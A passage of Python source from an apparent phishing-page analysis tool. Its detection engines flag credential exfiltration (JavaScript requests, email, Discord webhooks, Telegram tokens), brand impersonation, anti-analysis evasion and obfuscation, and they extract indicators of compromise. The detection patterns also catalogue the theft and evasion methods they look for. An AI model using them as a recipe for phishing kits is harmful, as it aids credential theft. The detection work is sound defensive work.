                    severity=Severity.CRITICAL,
                    evidence=ep,
                    mitre_id="T1567.000",
                ))

        # 3. XMLHttpRequest / fetch() / axios / jQuery.ajax / $.post
        ajax_patterns = [
            (r'(?:fetch|axios(?:\.post)?)\s*\(\s*["\']([^"\']+)["\']', "fetch/axios"),
            (r'XMLHttpRequest[^;]*\.open\s*\(\s*["\'](?:POST|GET)["\']\s*,\s*["\']([^"\']+)', "XMLHttpRequest"),
            (r'\$\.(?:ajax|post|get)\s*\(\s*["\']([^"\']+)', "jQuery AJAX"),
            (r'\.ajax\s*\(\s*\{[^}]*url\s*:\s*["\']([^"\']+)', "jQuery AJAX"),
            (r'new\s+WebSocket\s*\(\s*["\']([^"\']+)', "WebSocket"),
            (r'navigator\.sendBeacon\s*\(\s*["\']([^"\']+)', "sendBeacon"),
            (r'new\s+Image\(\)\.src\s*=\s*["\']([^"\']+)', "Tracking Pixel"),
        ]
        for pat, method in ajax_patterns:
            for m in re.finditer(pat, raw, re.I):
                url = m.group(1)
                if url.startswith("http") or url.startswith("//"):
                    endpoints.add(url)
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Data Exfiltration",
                        title=f"JavaScript {method} Exfiltration",
                        description=f"Data sent via {method} to: {url}",
                        severity=Severity.CRITICAL,
                        evidence=m.group(0)[:200],
                        mitre_id="T1041",
                    ))

        # 4. PHP mail() / smtp / email-based exfil
        email_exfil = re.findall(r'(?:mail\s*\(|smtp|phpmailer|sendmail).*?([a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z]{2,})', raw, re.I | re.S)
        for email in email_exfil:
            endpoints.add(f"email:{email}")
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Data Exfiltration",
                title="Email-Based Exfiltration",
                description=f"Credentials sent via email to: {email}",
                severity=Severity.CRITICAL,
                evidence=f"mail/smtp → {email}",
                mitre_id="T1048.003",
            ))

        # 5. Discord webhook exfil
        discord_hooks = re.findall(r'discord(?:app)?\.com/api/webhooks/(\d+/[A-Za-z0-9_-]+)', raw, re.I)
        for hook in discord_hooks:
            ep = f"discord.com/api/webhooks/{hook}"
            endpoints.add(ep)
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Data Exfiltration",
                title="Discord Webhook Exfiltration",
                description=f"Credentials exfiltrated to Discord webhook: {ep}",
                severity=Severity.CRITICAL,
                evidence=ep,
                mitre_id="T1567.000",
            ))

        # 6. Data URL / base64 exfil patterns
        if re.search(r'btoa\s*\(|atob\s*\(', js_combined):
            b64_urls = re.findall(r'(?:btoa|atob)\s*\([^)]+\).*?(?:fetch|XMLHttp|\.src|sendBeacon)', js_combined, re.S)
            if b64_urls:
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Data Exfiltration",
                    title="Base64-Encoded Exfiltration",
                    description="Data is base64-encoded before exfiltration",
                    severity=Severity.HIGH,
                    evidence="btoa()/atob() used with network call",
                    mitre_id="T1132.001",
                ))

        # 7. Hidden iframe exfil
        for iframe in parsed.iframes:
            src = iframe.get("src", "")
            if src and src.startswith("http"):
                endpoints.add(src)
                width = iframe.get("width", "")
                height = iframe.get("height", "")
                style = iframe.get("style", "")
                is_hidden = ("0" in width or "0" in height or
                            "display:none" in style.replace(" ", "") or
                            "visibility:hidden" in style.replace(" ", ""))
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Data Exfiltration",
                    title=f"{'Hidden ' if is_hidden else ''}IFrame Loading External Content",
                    description=f"IFrame src: {src}",
                    severity=Severity.HIGH if is_hidden else Severity.MEDIUM,
                    evidence=f"<iframe src='{src}' {'(hidden)' if is_hidden else ''}>",
                    mitre_id="T1185",
                ))

        report.exfil_endpoints = sorted(endpoints)


# ═══════════════════════════════════════════════════════════════════════
# SECTION 8 — ENGINE 3: BRAND SPOOFING DETECTOR
# ═══════════════════════════════════════════════════════════════════════

class BrandSpoofingEngine:
    """Identifies which legitimate brand the phishing page impersonates."""

    ENGINE_NAME = "Brand Spoofing"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        raw_lower = raw.lower()
        all_text = " ".join(parsed.all_text).lower()
        css_text = " ".join(parsed.styles).lower()
        title_text = " ".join(parsed.titles).lower()

        scores = {}

        for brand, sigs in BRAND_SIGNATURES.items():
            score = 0.0
            indicators = []

            # Domain references (high signal)
            for domain in sigs["domains"]:
                count = raw_lower.count(domain.lower())
                if count > 0:
                    score += min(count * 8, 30)
                    indicators.append(f"domain:{domain} (×{count})")

            # Keywords
            for kw in sigs["keywords"]:
                if kw.lower() in raw_lower:
                    score += 5
                    indicators.append(f"keyword:'{kw}'")

            # Title match (strong signal)
            for kw in sigs["keywords"]:
                if kw.lower() in title_text:
                    score += 15
                    indicators.append(f"title contains '{kw}'")

            # Image patterns
            for pat in sigs["image_patterns"]:
                if re.search(pat, raw_lower):
                    score += 10
                    indicators.append(f"image:{pat}")

            # CSS/brand color hints
            for hint in sigs["css_hints"]:
                if hint.lower() in raw_lower or hint.lower() in css_text:
                    score += 3
                    indicators.append(f"css:{hint}")

            # Favicon references
            for link in parsed.links:
                href = (link.get("href", "") or "").lower()
                rel = (link.get("rel", "") or "").lower()
                if "icon" in rel:
                    for domain in sigs["domains"]:
                        if domain in href:
                            score += 12
                            indicators.append(f"favicon from {domain}")

            if score > 10:
                confidence = min(100, score)
                scores[brand] = (confidence, indicators)

        # Sort by confidence
        sorted_brands = sorted(scores.items(), key=lambda x: x[1][0], reverse=True)

        for brand, (conf, indicators) in sorted_brands[:3]:
            bm = BrandMatch(brand=brand, confidence=round(conf, 1), indicators=indicators[:10])
            report.brand_matches.append(bm)
            if conf >= 30:
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Brand Spoofing",
                    title=f"Impersonates {brand}",
                    description=f"Page spoofs {brand} branding with {conf:.0f}% confidence",
                    severity=Severity.HIGH if conf >= 50 else Severity.MEDIUM,
                    evidence="; ".join(indicators[:5]),
                    mitre_id="T1566.003",
                ))

        # Check for legitimate-looking domain references that don't match actual hosting
        for brand, sigs in BRAND_SIGNATURES.items():
            for domain in sigs["domains"]:
                # Look for domain in visible text (not in actual URLs)
                text_refs = re.findall(rf'\b{re.escape(domain)}\b', all_text)
                if text_refs:
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Brand Spoofing",
                        title=f"Brand Domain Displayed in Page Text",
                        description=f"'{domain}' shown in visible text to appear legitimate",
                        severity=Severity.MEDIUM,
                        evidence=f"{domain} found {len(text_refs)}× in visible text",
                        mitre_id="T1566.003",
                    ))
                    break  # one per brand


# ═══════════════════════════════════════════════════════════════════════
# SECTION 9 — ENGINE 4: EVASION TECHNIQUE DETECTOR
# ═══════════════════════════════════════════════════════════════════════

class EvasionEngine:
    """Detects anti-analysis and evasion techniques."""

    ENGINE_NAME = "Evasion Detection"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        evasions = set()
        js_combined = "\n".join(parsed.scripts)
        raw_lower = raw.lower()

        # ── Bot Detection / Anti-Automation ──
        bot_patterns = [
            (r'navigator\.webdriver', "WebDriver detection", "Checks if browser is automated (Selenium/Puppeteer)"),
            (r'window\.__phantom|phantomjs|phantom\.exit', "PhantomJS detection", "Detects PhantomJS headless browser"),
            (r'window\.callPhantom|_phantom', "Phantom detection variant", "Alternative PhantomJS detection"),
            (r'navigator\.languages\.length\s*===?\s*0', "Language check", "Bots often have empty language arrays"),
            (r'(?:screen\.height|screen\.width)\s*===?\s*0', "Screen dimension check", "Bots report 0 dimensions"),
            (r'Modernizr|hasTouch|ontouchstart', "Touch capability check", "Verifies real device capabilities"),
            (r'chrome\.runtime|window\.chrome', "Chrome runtime check", "Verifies running in real Chrome"),
            (r'HTMLElement\.prototype|__proto__', "Prototype tampering check", "Detects instrumented browsers"),
            (r'Function\.prototype\.toString', "Function toString override", "Detects monkey-patched functions"),
        ]
        for pat, name, desc in bot_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("Bot Detection")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"Bot Detection: {name}",
                    description=desc,
                    severity=Severity.MEDIUM,
                    evidence=pat,
                    mitre_id="T1497.001",
                ))

        # ── User-Agent Filtering ──
        ua_patterns = [
            r'navigator\.userAgent',
            r'user[-_]?agent',
            r'HTTP_USER_AGENT',
            r'\$_SERVER\s*\[\s*["\']HTTP_USER_AGENT',
        ]
        ua_block_patterns = [
            r'(?:googlebot|bingbot|yahoo|crawler|spider|bot|crawl|slurp|baidu|yandex)',
        ]
        for pat in ua_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("User-Agent Filtering")
                # Check if it's blocking crawlers
                for bp in ua_block_patterns:
                    if re.search(bp, raw, re.I):
                        report.findings.append(Finding(
                            engine=self.ENGINE_NAME, category="Evasion",
                            title="User-Agent Crawler Blocking",
                            description="Blocks search engine crawlers and security scanners by User-Agent string",
                            severity=Severity.HIGH,
                            evidence=f"UA check + crawler keywords detected",
                            mitre_id="T1480.001",
                        ))
                        break
                else:
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Evasion",
                        title="User-Agent Inspection",
                        description="Page inspects browser User-Agent string (potential selective targeting)",
                        severity=Severity.MEDIUM,
                        evidence=pat,
                        mitre_id="T1480.001",
                    ))
                break

        # ── Geofencing / IP-based Filtering ──
        geo_patterns = [
            (r'geoplugin|ipapi|ip-api|ipinfo|ipgeolocation|freegeoip|geolocation-db', "GeoIP API usage"),
            (r'country[-_]?code|geo[-_]?block|allowed[-_]?countries', "Country-based filtering logic"),
            (r'\$_SERVER\s*\[\s*["\']REMOTE_ADDR', "Server-side IP capture (PHP)"),
            (r'navigator\.geolocation', "HTML5 Geolocation API"),
            (r'Intl\.DateTimeFormat.*resolvedOptions.*timeZone', "Timezone-based geofencing"),
        ]
        for pat, desc in geo_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("Geofencing / IP Filtering")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"Geofencing: {desc}",
                    description=f"Page uses geographic filtering to selectively serve phishing content",
                    severity=Severity.HIGH,
                    evidence=pat,
                    mitre_id="T1480.001",
                ))

        # ── Anti-Debugging / DevTools Detection ──
        debug_patterns = [
            (r'debugger\s*;', "Debugger statement", "Pauses execution when DevTools open"),
            (r'console\.(clear|log)\s*=', "Console override", "Disables console logging"),
            (r'devtools|firebug', "DevTools detection", "Detects open developer tools"),
            (r'outerHeight\s*-\s*innerHeight\s*>', "Window size differential", "Detects DevTools panel by size change"),
            (r'__REACT_DEVTOOLS|__VUE_DEVTOOLS', "Framework DevTools check", "Detects React/Vue developer tools"),
        ]
        for pat, name, desc in debug_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("Anti-Debugging")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"Anti-Debug: {name}",
                    description=desc,
                    severity=Severity.MEDIUM,
                    evidence=pat,
                    mitre_id="T1497.001",
                ))

        # ── Referrer Checking ──
        ref_patterns = [
            r'document\.referrer',
            r'HTTP_REFERER',
            r'\$_SERVER\s*\[\s*["\']HTTP_REFERER',
        ]
        for pat in ref_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("Referrer Validation")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title="Referrer Validation",
                    description="Checks HTTP Referrer — may only serve phishing to users from specific sources (email links, SMS)",
                    severity=Severity.MEDIUM,
                    evidence=pat,
                    mitre_id="T1480.001",
                ))
                break

        # ── Right-click / Copy / Select Blocking ──
        ui_block_patterns = [
            (r'oncontextmenu\s*=\s*["\']?\s*(?:return\s+false|event\.preventDefault)', "Right-click disabled"),
            (r'onselectstart\s*=\s*["\']?\s*return\s+false', "Text selection disabled"),
            (r'oncopy\s*=\s*["\']?\s*return\s+false', "Copy disabled"),
            (r'user-select\s*:\s*none', "CSS text selection disabled"),
            (r'onkeydown.*(?:F12|123|ctrl.*shift.*[ij])', "Keyboard shortcut blocking"),
        ]
        for pat, name in ui_block_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("UI Interaction Blocking")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"UI Block: {name}",
                    description="Prevents user from inspecting page content",
                    severity=Severity.LOW,
                    evidence=pat,
                    mitre_id="T1497",
                ))

        # ── Timing-based Evasion ──
        timing_patterns = [
            (r'setTimeout\s*\(.*(?:redirect|location|window\.location)', "Delayed redirect"),
            (r'setInterval\s*\(.*(?:check|detect|verify)', "Periodic check loop"),
        ]
        for pat, name in timing_patterns:
            if re.search(pat, raw, re.I | re.S):
                evasions.add("Timing-Based Evasion")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"Timing: {name}",
                    description="Uses timing-based techniques to evade automated analysis",
                    severity=Severity.LOW,
                    evidence=pat,
                    mitre_id="T1497.003",
                ))

        # ── CAPTCHA / Challenge ──
        captcha_patterns = [
            r'recaptcha|hcaptcha|turnstile|captcha|challenge',
            r'grecaptcha|g-recaptcha',
            r'cf-turnstile',
        ]
        for pat in captcha_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("CAPTCHA / Challenge")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title="CAPTCHA / Human Verification",
                    description="Uses CAPTCHA to block automated scanners while allowing human victims through",
                    severity=Severity.MEDIUM,
                    evidence=pat,
                    mitre_id="T1480.001",
                ))
                break

        # ── Cloaking: <noscript> redirect ──
        noscript_redirect = re.search(r'<noscript>.*?(?:redirect|refresh|location)', raw, re.I | re.S)
        if noscript_redirect:
            evasions.add("NoScript Cloaking")
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Evasion",
                title="NoScript Redirect Cloaking",
                description="Redirects non-JS browsers (crawlers) away while serving phishing to real users",
                severity=Severity.HIGH,
                evidence=noscript_redirect.group(0)[:100],
                mitre_id="T1480.001",
            ))

        # ── Meta refresh redirect ──
        for meta in parsed.metas:
            eq = meta.get("http-equiv", "").lower()
            content = meta.get("content", "")
            if eq == "refresh" and content:
                evasions.add("Meta Refresh Redirect")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title="Meta Refresh Redirect",
                    description=f"Auto-redirect via meta refresh: {content}",
                    severity=Severity.MEDIUM,
                    evidence=f"<meta http-equiv='refresh' content='{content}'>",
                    mitre_id="T1036.005",
                ))

        # ── Canvas / WebGL Fingerprinting ──
        fp_patterns = [
            (r'canvas.*toDataURL|getContext\s*\(\s*["\']2d["\'].*toDataURL', "Canvas fingerprinting"),
            (r'webgl.*getParameter|UNMASKED_RENDERER', "WebGL fingerprinting"),
            (r'AudioContext|createOscillator', "Audio fingerprinting"),
            (r'getBattery|navigator\.battery', "Battery API fingerprinting"),
        ]
        for pat, name in fp_patterns:
            if re.search(pat, raw, re.I):
                evasions.add("Browser Fingerprinting")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Evasion",
                    title=f"Fingerprinting: {name}",
                    description="Fingerprints visitors for tracking or to filter out VMs/sandboxes",
                    severity=Severity.MEDIUM,
                    evidence=pat,
                    mitre_id="T1082",
                ))

        report.evasion_techniques = sorted(evasions)


# ═══════════════════════════════════════════════════════════════════════
# SECTION 10 — ENGINE 5: OBFUSCATION DEOBFUSCATOR
# ═══════════════════════════════════════════════════════════════════════

class ObfuscationEngine:
    """Detects and attempts to deobfuscate hidden code."""

    ENGINE_NAME = "Obfuscation Analysis"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        obfuscation_methods = set()
        decoded_strings = []
        js_combined = "\n".join(parsed.scripts)

        # ── Base64 Encoded Content ──
        b64_chunks = re.findall(r'(?:atob|btoa|base64[-_]?decode|base64_decode)\s*\(\s*["\']([A-Za-z0-9+/=]{20,})["\']', raw, re.I)
        # Also standalone large b64 blocks
        b64_standalone = re.findall(r'["\']([A-Za-z0-9+/=]{40,})["\']', raw)
        all_b64 = list(set(b64_chunks + b64_standalone))

        for chunk in all_b64[:20]:
            try:
                decoded = base64.b64decode(chunk + "==").decode("utf-8", errors="ignore")
                if self._is_meaningful(decoded):
                    decoded_strings.append(f"[base64] {decoded[:200]}")
                    obfuscation_methods.add("Base64 Encoding")
            except Exception:
                pass

        if obfuscation_methods & {"Base64 Encoding"}:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Obfuscation",
                title="Base64 Encoded Content",
                description=f"Found {len(all_b64)} base64-encoded strings; {len(decoded_strings)} decoded to meaningful content",
                severity=Severity.HIGH,
                evidence=decoded_strings[0][:150] if decoded_strings else "base64 blocks found",
                mitre_id="T1027.010",
            ))

        # ── String.fromCharCode ──
        charcode_matches = re.findall(
            r'String\.fromCharCode\s*\(([\d,\s]+)\)', raw, re.I
        )
        for match in charcode_matches[:10]:
            try:
                nums = [int(n.strip()) for n in match.split(",") if n.strip().isdigit()]
                decoded = "".join(chr(n) for n in nums if 0 < n < 0x10000)
                if self._is_meaningful(decoded):
                    decoded_strings.append(f"[charCode] {decoded[:200]}")
                    obfuscation_methods.add("CharCode Encoding")
            except Exception:
                pass

        if "CharCode Encoding" in obfuscation_methods:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Obfuscation",
                title="String.fromCharCode Obfuscation",
                description=f"JavaScript uses char-code arrays to hide strings",
                severity=Severity.HIGH,
                evidence=decoded_strings[-1][:150] if decoded_strings else "fromCharCode calls",
                mitre_id="T1027",
            ))

        # ── Hex-encoded strings ──
        hex_strings = re.findall(r'(?:\\x[0-9a-fA-F]{2}){4,}', raw)
        for hs in hex_strings[:10]:
            try:
                decoded = bytes(hs, 'utf-8').decode('unicode_escape')
                if self._is_meaningful(decoded):
                    decoded_strings.append(f"[hex] {decoded[:200]}")
                    obfuscation_methods.add("Hex Encoding")
            except Exception:
                pass

        if "Hex Encoding" in obfuscation_methods:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Obfuscation",
                title="Hex-Encoded Strings",
                description="Content hidden using hex escape sequences",
                severity=Severity.MEDIUM,
                evidence=decoded_strings[-1][:150] if decoded_strings else "hex strings found",
                mitre_id="T1027",
            ))

        # ── Unicode escape ──
        unicode_strings = re.findall(r'(?:\\u[0-9a-fA-F]{4}){4,}', raw)
        for us in unicode_strings[:10]:
            try:
                decoded = us.encode().decode('unicode_escape')
                if self._is_meaningful(decoded):
                    decoded_strings.append(f"[unicode] {decoded[:200]}")
                    obfuscation_methods.add("Unicode Escape")
            except Exception:
                pass

        # ── eval() / Function() constructor ──
        eval_patterns = [
            (r'\beval\s*\(', "eval()"),
            (r'new\s+Function\s*\(', "Function() constructor"),
            (r'setTimeout\s*\(\s*["\']', "setTimeout with string"),
            (r'setInterval\s*\(\s*["\']', "setInterval with string"),
            (r'document\.write\s*\(', "document.write()"),
        ]
        for pat, name in eval_patterns:
            matches = re.findall(pat, raw, re.I)
            if matches:
                obfuscation_methods.add(f"Dynamic Execution ({name})")
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Obfuscation",
                    title=f"Dynamic Code Execution: {name}",
                    description=f"Found {len(matches)} instance(s) of {name} — code executed at runtime to evade static analysis",
                    severity=Severity.HIGH,
                    evidence=f"{len(matches)}× {name}",
                    mitre_id="T1027",
                ))

        # ── Heavy obfuscation indicators ──
        # Check entropy of script blocks
        for i, script in enumerate(parsed.scripts):
            if len(script) > 200:
                entropy = self._shannon_entropy(script)
                if entropy > 5.5:
                    obfuscation_methods.add("High-Entropy Code")
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Obfuscation",
                        title=f"High-Entropy Script Block (Shannon: {entropy:.2f})",
                        description=f"Script block {i+1} ({len(script)} chars) has abnormally high entropy, suggesting obfuscation/packing",
                        severity=Severity.MEDIUM,
                        evidence=f"entropy={entropy:.2f}, length={len(script)}",
                        mitre_id="T1027.002",
                    ))

        # ── JavaScript packer signatures ──
        packer_patterns = [
            (r'eval\(function\(p,a,c,k,e,[dr]\)', "Dean Edwards Packer"),
            (r'_0x[a-f0-9]{4,}', "Obfuscator.io / hex variable names"),
            (r'var\s+_\w+\s*=\s*\[.*?\];', "Array-based string obfuscation"),
            (r'JSFuck|jsfuck|\(\s*!\s*\[\s*\]\s*\+\s*\[\s*\]\s*\)', "JSFuck encoding"),
            (r'JJEncode|jjencode', "JJEncode"),
            (r'\\x[0-9a-f]{2}.*\\x[0-9a-f]{2}.*\\x[0-9a-f]{2}.*function', "Hex-obfuscated functions"),
        ]
        for pat, name in packer_patterns:
            if re.search(pat, raw, re.I):
                obfuscation_methods.add(name)
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Obfuscation",
                    title=f"Packer/Obfuscator: {name}",
                    description=f"Code processed with {name}",
                    severity=Severity.HIGH,
                    evidence=pat,
                    mitre_id="T1027.002",
                ))

        # ── PHP obfuscation ──
        php_patterns = [
            (r'<\?php.*?eval\s*\(.*?base64_decode', "PHP eval+base64"),
            (r'str_rot13|gzinflate|gzuncompress', "PHP compression obfuscation"),
            (r'preg_replace.*?/e', "PHP preg_replace code execution"),
            (r'assert\s*\(.*?\$', "PHP assert code execution"),
        ]
        for pat, name in php_patterns:
            if re.search(pat, raw, re.I | re.S):
                obfuscation_methods.add(name)
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Obfuscation",
                    title=f"PHP Obfuscation: {name}",
                    description=f"Server-side code uses {name}",
                    severity=Severity.HIGH,
                    evidence=pat,
                    mitre_id="T1027",
                ))

        report.obfuscation_methods = sorted(obfuscation_methods)
        report.decoded_strings = decoded_strings

    def _shannon_entropy(self, data):
        if not data:
            return 0.0
        freq = Counter(data)
        length = len(data)
        return -sum((c / length) * math.log2(c / length) for c in freq.values() if c > 0)

    def _is_meaningful(self, s):
        if len(s) < 4:
            return False
        printable_ratio = sum(1 for c in s if c in string.printable) / len(s)
        alpha_ratio = sum(1 for c in s if c.isalpha()) / max(len(s), 1)
        has_structure = any(c in s for c in ['<', '>', '(', ')', '=', '.', '/', ':'])
        return (printable_ratio > 0.75 and (alpha_ratio > 0.3 or has_structure))


# ═══════════════════════════════════════════════════════════════════════
# SECTION 11 — ENGINE 6: KIT FAMILY MATCHER
# ═══════════════════════════════════════════════════════════════════════

class KitFamilyEngine:
    """Matches against known phishing kit family signatures."""

    ENGINE_NAME = "Kit Family Matching"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        raw_lower = raw.lower()

        for kit in KIT_FAMILY_SIGNATURES:
            matched = []
            for indicator in kit["indicators"]:
                hits = re.findall(indicator, raw, re.I)
                if hits:
                    matched.append(indicator)

            if matched:
                ratio = len(matched) / len(kit["indicators"])
                confidence = min(100, round(ratio * 100 + (len(matched) * 10), 1))

                km = KitMatch(
                    family=kit["family"],
                    confidence=confidence,
                    description=kit["description"],
                    indicators=[m for m in matched[:5]],
                )
                report.kit_matches.append(km)

                sev = Severity.CRITICAL if confidence >= 60 else Severity.HIGH if confidence >= 30 else Severity.MEDIUM
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Kit Family",
                    title=f"Matches Kit Family: {kit['family']}",
                    description=f"{kit['description']} — {confidence:.0f}% confidence ({len(matched)}/{len(kit['indicators'])} indicators)",
                    severity=sev,
                    evidence="; ".join(matched[:3]),
                    mitre_id="T1566.003",
                ))

        # Sort by confidence
        report.kit_matches.sort(key=lambda k: k.confidence, reverse=True)


# ═══════════════════════════════════════════════════════════════════════
# SECTION 12 — ENGINE 7: IOC EXTRACTOR
# ═══════════════════════════════════════════════════════════════════════

class IOCExtractor:
    """Extract all Indicators of Compromise."""

    ENGINE_NAME = "IOC Extraction"

    # IPs to exclude (localhost, private ranges)
    PRIVATE_IP_RANGES = [
        r'^127\.', r'^10\.', r'^172\.(1[6-9]|2\d|3[01])\.', r'^192\.168\.',
        r'^0\.', r'^255\.', r'^224\.', r'^169\.254\.',
    ]

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        seen = set()

        # ── URLs ──
        url_pattern = r'https?://[^\s"\'<>\)\]}{,]+'
        for m in re.finditer(url_pattern, raw):
            url = m.group(0).rstrip(".,;:)")
            if url not in seen and len(url) < 500:
                seen.add(url)
                report.iocs.append(IOC("url", url, "URL found in page source"))

        # ── Domains (from URLs) ──
        domain_pattern = r'https?://([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})'
        for m in re.finditer(domain_pattern, raw):
            domain = m.group(1).lower()
            key = f"domain:{domain}"
            if key not in seen and "." in domain:
                seen.add(key)
                report.iocs.append(IOC("domain", domain, "Domain extracted from URL"))

        # ── IP Addresses ──
        ip_pattern = r'\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b'
        for m in re.finditer(ip_pattern, raw):
            ip = m.group(1)
            key = f"ip:{ip}"
            if key not in seen:
                # Validate and skip private
                parts = ip.split(".")
                if all(0 <= int(p) <= 255 for p in parts):
                    is_private = any(re.match(priv, ip) for priv in self.PRIVATE_IP_RANGES)
                    if not is_private:
                        seen.add(key)
                        report.iocs.append(IOC("ip", ip, "Public IP address in source"))

        # ── Email Addresses ──
        email_pattern = r'[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z]{2,}'
        for m in re.finditer(email_pattern, raw):
            email = m.group(0).lower()
            key = f"email:{email}"
            if key not in seen:
                seen.add(key)
                report.iocs.append(IOC("email", email, "Email address in source"))

        # ── Telegram Bot Tokens ──
        tg_tokens = re.findall(r'(\d{8,12}:[A-Za-z0-9_-]{35})', raw)
        for token in tg_tokens:
            key = f"telegram:{token}"
            if key not in seen:
                seen.add(key)
                report.iocs.append(IOC("telegram_bot_token", token, "Telegram Bot API token"))

        # ── Telegram Chat IDs ──
        chat_ids = re.findall(r'chat_id[=:]\s*["\']?(-?\d{5,})', raw, re.I)
        for cid in chat_ids:
            key = f"tg_chat:{cid}"
            if key not in seen:
                seen.add(key)
                report.iocs.append(IOC("telegram_chat_id", cid, "Telegram chat ID for exfil"))

        # ── Discord Webhooks ──
        discord_hooks = re.findall(r'(discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_-]+)', raw, re.I)
        for hook in discord_hooks:
            key = f"discord:{hook}"
            if key not in seen:
                seen.add(key)
                report.iocs.append(IOC("discord_webhook", hook, "Discord webhook for exfil"))

        # ── File Hashes in source ──
        md5_pattern = r'\b([a-fA-F0-9]{32})\b'
        sha256_pattern = r'\b([a-fA-F0-9]{64})\b'
        for m in re.finditer(sha256_pattern, raw):
            h = m.group(1).lower()
            key = f"sha256:{h}"
            if key not in seen:
                seen.add(key)
                report.iocs.append(IOC("sha256", h, "SHA-256 hash in source"))

        # ── External script sources ──
        for src in parsed.script_srcs:
            if src.startswith("http") and f"script:{src}" not in seen:
                seen.add(f"script:{src}")
                report.iocs.append(IOC("external_script", src, "External JS loaded"))

        # Summary finding
        type_counts = Counter(ioc.ioc_type for ioc in report.iocs)
        if report.iocs:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="IOC Summary",
                title=f"Extracted {len(report.iocs)} Indicators of Compromise",
                description=", ".join(f"{count} {t}" for t, count in type_counts.most_common()),
                severity=Severity.INFO,
                evidence=f"Total IOCs: {len(report.iocs)}",
            ))


# ═══════════════════════════════════════════════════════════════════════
# SECTION 13 — ENGINE 8: STRUCTURAL ANALYSIS & RISK SCORING
# ═══════════════════════════════════════════════════════════════════════

class StructuralAnalyzer:
    """Analyzes page structure for phishing indicators."""

    ENGINE_NAME = "Structural Analysis"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        summary = {
            "forms": len(parsed.forms),
            "inputs": sum(len(f["inputs"]) for f in parsed.forms),
            "scripts_inline": len(parsed.scripts),
            "scripts_external": len(parsed.script_srcs),
            "iframes": len(parsed.iframes),
            "hidden_inputs": len(parsed.hidden_inputs),
            "images": len(parsed.images),
            "links": len(parsed.links),
            "total_size": len(raw),
            "titles": parsed.titles,
        }
        report.structure_summary = summary

        # ── Suspicious structural patterns ──

        # Single-page login (most phishing kits are single-page)
        if len(parsed.forms) >= 1 and summary["inputs"] <= 15 and len(raw) < 200000:
            has_password = any(
                any(inp.get("type") == "password" for inp in f["inputs"])
                for f in parsed.forms
            )
            if has_password:
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Structure",
                    title="Single-Page Login Form Pattern",
                    description="Page contains a simple login form — classic phishing page structure",
                    severity=Severity.MEDIUM,
                    evidence=f"{len(parsed.forms)} form(s), {summary['inputs']} input(s)",
                ))

        # Hidden inputs carrying tracking/victim data
        suspicious_hidden = []
        for inp in parsed.hidden_inputs:
            name = (inp.get("name", "") or "").lower()
            value = inp.get("value", "") or ""
            if any(kw in name for kw in ["token", "track", "victim", "ip", "session", "uid", "rid"]):
                suspicious_hidden.append(f"{name}={value[:30]}")

        if suspicious_hidden:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Structure",
                title="Suspicious Hidden Form Fields",
                description=f"Hidden inputs carry tracking/session data: {'; '.join(suspicious_hidden[:5])}",
                severity=Severity.MEDIUM,
                evidence="; ".join(suspicious_hidden[:5]),
                mitre_id="T1056.003",
            ))

        # Blank or generic title
        if parsed.titles:
            title = parsed.titles[0].lower()
            generic_titles = ["sign in", "login", "verify", "update", "confirm",
                              "security", "account", "important", "action required"]
            for gt in generic_titles:
                if gt in title:
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Structure",
                        title=f"Generic Phishing Page Title",
                        description=f"Page title '{parsed.titles[0]}' uses common phishing terminology",
                        severity=Severity.LOW,
                        evidence=f"<title>{parsed.titles[0]}</title>",
                    ))
                    break
        elif not parsed.titles:
            report.findings.append(Finding(
